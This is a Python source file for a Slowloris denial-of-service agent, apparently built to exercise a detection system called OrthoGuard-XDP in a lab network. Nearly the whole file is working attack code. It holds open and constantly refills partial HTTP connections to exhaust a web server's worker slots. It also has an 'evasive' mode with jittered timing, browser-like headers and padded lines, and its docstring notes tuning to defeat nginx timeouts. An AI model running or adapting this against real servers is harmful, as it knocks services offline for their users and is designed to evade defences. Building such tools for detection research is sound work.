#!/usr/bin/env python3
"""Slowloris agent for OrthoGuard-XDP (live sockets only, Rule 8).

Phase 3 rework: single-threaded selectors-based connection manager that
CONTINUOUSLY MAINTAINS --conns active partial-HTTP connections,
immediately replenishing any socket the server closes. Phase 2 measured
that a thread-per-connection agent plateaued at nginx active~118
(<128 worker_connections, excess accepted+closed/backlogged so the
health probe always found a slot) and mass-expired at the ~12s
client_header_timeout. Replenishment + keepalive cadence strictly
faster than the header timeout (baseline 1.5-2.5s; evasive jittered
0.8-4.5s, totals 250-850B padded lines) keeps worker slots saturated
indefinitely for the session duration.

Exactly one JSON object is printed to stdout. SIGTERM/SIGINT stops the
loop gracefully (in-flight sockets are closed).
"""

import argparse
import errno
import json
import random
import selectors
import signal
import socket
import sys
import threading
import time

STOP = threading.Event()


def _signal_handler(signum, frame):
    STOP.set()


def build_parser():
    parser = argparse.ArgumentParser(description="Slowloris (live sockets)")
    parser.add_argument("--mode", choices=["baseline", "evasive"],
                        default="baseline")
    parser.add_argument("--duration", type=float, default=20.0)
    parser.add_argument("--conns", type=int, default=160,
                        help="target active partial connections to maintain")
    parser.add_argument("--target", default="10.10.2.2")
    parser.add_argument("--port", type=int, default=8080)
    parser.add_argument("--source-ip", default="10.10.1.2")
    parser.add_argument("--seed", type=int, default=42)
    parser.add_argument("--output", default=None)
    return parser


def evasive_initial_block(rng, target, port):
    lines = [
        "GET / HTTP/1.1",
        "Host: %s:%d" % (target, port),
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language: en-US,en;q=0.9",
        "Connection: keep-alive",
    ]
    total_target = rng.randint(250, 850)
    base = "\r\n".join(lines) + "\r\n"
    prefix = "X-Pad-0: "
    remaining = total_target - len(base) - 2
    pad_len = max(remaining - len(prefix), 1)
    block = base + prefix + ("x" * pad_len) + "\r\n"
    return block.encode("ascii")


def evasive_keepalive_line(rng, idx):
    name = "X-Pad-%d" % idx
    line_target = rng.randint(250, 850)
    prefix = name + ": "
    pad_len = max(line_target - len(prefix) - 2, 1)
    return (prefix + ("x" * pad_len) + "\r\n").encode("ascii")


class Conn:
    __slots__ = ("sock", "state", "out", "next_send", "tick", "opened")

    def __init__(self, sock):
        self.sock = sock
        self.state = "connecting"  # or "open"
        self.out = b""
        self.next_send = 0.0
        self.tick = 0
        self.opened = False


def main(argv=None):
    args = build_parser().parse_args(argv)
    signal.signal(signal.SIGTERM, _signal_handler)
    signal.signal(signal.SIGINT, _signal_handler)
    rng = random.Random(args.seed)
    sel = selectors.DefaultSelector()
    conns = {}  # fileno -> Conn (connecting + open)
    start = time.monotonic()
    deadline = start + args.duration

    conns_opened = 0
    conns_failed = 0
    failed_attempts = 0
    replacements = 0
    reached_full = False
    keepalives_sent = 0
    bytes_sent = 0
    send_errors = 0
    next_attempt_ts = 0.0  # reconnect pacing: avoid accept/close churn vs a saturated server

    def new_attempt(now):
        nonlocal failed_attempts
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            sock.setblocking(False)
            sock.bind((args.source_ip, 0))
            rc = sock.connect_ex((args.target, args.port))
        except OSError:
            failed_attempts += 1
            try:
                sock.close()
            except OSError:
                pass
            return None
        if rc not in (0, errno.EINPROGRESS, errno.EAGAIN, errno.EWOULDBLOCK):
            failed_attempts += 1
            try:
                sock.close()
            except OSError:
                pass
            return None
        conn = Conn(sock)
        conns[sock.fileno()] = conn
        sel.register(sock, selectors.EVENT_WRITE, conn)
        return conn

    def drop(conn, was_opened):
        nonlocal conns_failed
        fd = conn.sock.fileno()
        try:
            sel.unregister(conn.sock)
        except Exception:
            pass
        try:
            conn.sock.close()
        except OSError:
            pass
        conns.pop(fd, None)
        if was_opened:
            conns_failed += 1

    def queue_send(conn, data):
        nonlocal bytes_sent
        conn.out += data
        bytes_sent += len(data)

    def update_events(conn):
        events = selectors.EVENT_WRITE if conn.state == 'connecting' else selectors.EVENT_READ
        if conn.state != 'connecting' and conn.out:
            events |= selectors.EVENT_WRITE
        try:
            sel.modify(conn.sock, events, conn)
        except Exception:
            pass

    def on_connected(conn, now):
        nonlocal conns_opened, replacements, reached_full
        conn.state = "open"
        conn.opened = True
        conns_opened += 1
        if reached_full:
            replacements += 1
        elif sum(1 for c in conns.values() if c.opened) >= args.conns:
            reached_full = True
        if args.mode == "baseline":
            queue_send(conn, b"GET / HTTP/1.1\r\n")
            conn.next_send = now + rng.uniform(1.5, 2.5)
        else:
            queue_send(conn, evasive_initial_block(rng, args.target, args.port))
            conn.next_send = now + rng.uniform(0.8, 4.5)
            conn.tick = 1
        update_events(conn)

    # Initial fill.
    while len(conns) < args.conns and not STOP.is_set() and time.monotonic() < deadline:
        if new_attempt(time.monotonic()) is None:
            time.sleep(0.01)

    while not STOP.is_set():
        now = time.monotonic()
        if now >= deadline:
            break
        # Replenish losses (paced: max ~40 new attempts/s so a server at
        # worker_connections capacity is held saturated without churn CPU).
        while len(conns) < args.conns and not STOP.is_set() and now >= next_attempt_ts:
            if new_attempt(now) is None:
                break
            next_attempt_ts = time.monotonic() + 0.025
        # Next interesting time: earliest keepalive deadline.
        timeout = 0.05
        opened_conns = [c for c in conns.values() if c.opened]
        wake_ts = next_attempt_ts if len(conns) < args.conns else None
        if opened_conns:
            nxt = min(c.next_send for c in opened_conns)
            wake_ts = nxt if wake_ts is None else min(wake_ts, nxt)
        if wake_ts is not None:
            timeout = max(0.01, wake_ts - now)
        events = sel.select(timeout)
        now = time.monotonic()
        for key, mask in events:
            conn = key.data
            if key.fd not in conns:
                continue
            if conn.state == "connecting":
                if mask & selectors.EVENT_WRITE:
                    err = conn.sock.getsockopt(
                        socket.SOL_SOCKET, socket.SO_ERROR)
                    if err != 0:
                        drop(conn, was_opened=False)
                        failed_attempts += 1
                        continue
                    on_connected(conn, now)
                continue
            # Open conn: peer close detection.
            if mask & selectors.EVENT_READ:
                try:
                    peek = conn.sock.recv(4096, socket.MSG_PEEK)
                except (ConnectionResetError, BrokenPipeError):
                    peek = b""
                except BlockingIOError:
                    peek = None
                except OSError:
                    peek = b""
                if peek == b"":
                    drop(conn, was_opened=True)
                    continue
                # Unexpected payload (server spoke): drain and ignore.
                if peek:
                    try:
                        conn.sock.recv(4096)
                    except OSError:
                        drop(conn, was_opened=True)
                        continue
            if mask & selectors.EVENT_WRITE and conn.out:
                try:
                    sent = conn.sock.send(conn.out)
                    conn.out = conn.out[sent:]
                except (BrokenPipeError, ConnectionResetError):
                    send_errors += 1
                    drop(conn, was_opened=True)
                    continue
                except BlockingIOError:
                    pass
                except OSError:
                    send_errors += 1
                    drop(conn, was_opened=True)
                    continue
                update_events(conn)
        # Due keepalives + flush pending output on open conns.
        now = time.monotonic()
        for conn in list(conns.values()):
            if conn.state != "open":
                continue
            if now >= conn.next_send:
                if args.mode == "baseline":
                    payload = b"X-a: b\r\n"
                    interval = rng.uniform(1.5, 2.5)
                else:
                    payload = evasive_keepalive_line(rng, conn.tick)
                    conn.tick += 1
                    interval = rng.uniform(0.8, 4.5)
                conn.out += payload
                bytes_sent += len(payload)
                keepalives_sent += 1
                conn.next_send = now + interval
            if conn.out:
                try:
                    sent = conn.sock.send(conn.out)
                    conn.out = conn.out[sent:]
                except (BrokenPipeError, ConnectionResetError):
                    send_errors += 1
                    drop(conn, was_opened=True)
                except BlockingIOError:
                    pass
                except OSError:
                    send_errors += 1
                    drop(conn, was_opened=True)
                else:
                    update_events(conn)

    active_at_end = sum(1 for c in conns.values() if c.opened)
    for conn in list(conns.values()):
        try:
            sel.unregister(conn.sock)
        except Exception:
            pass
        try:
            conn.sock.close()
        except OSError:
            pass
    conns.clear()
    sel.close()
    result = {
        "mode": args.mode,
        "duration_s": time.monotonic() - start,
        "conns_requested": args.conns,
        "conns_opened": conns_opened,
        "conns_failed": conns_failed,
        "active_at_end": active_at_end,
        "keepalives_sent": keepalives_sent,
        "bytes_sent": bytes_sent,
        "send_errors": send_errors,
        "replacements": replacements,
        "failed_attempts": failed_attempts,
    }
    if args.output:
        try:
            with open(args.output, "w", encoding="utf-8") as fh:
                fh.write(json.dumps(result, sort_keys=True) + "\n")
        except OSError as exc:
            print("attack_slowloris: cannot write --output: %s" % exc,
                  file=sys.stderr)
    print(json.dumps(result, sort_keys=True), flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
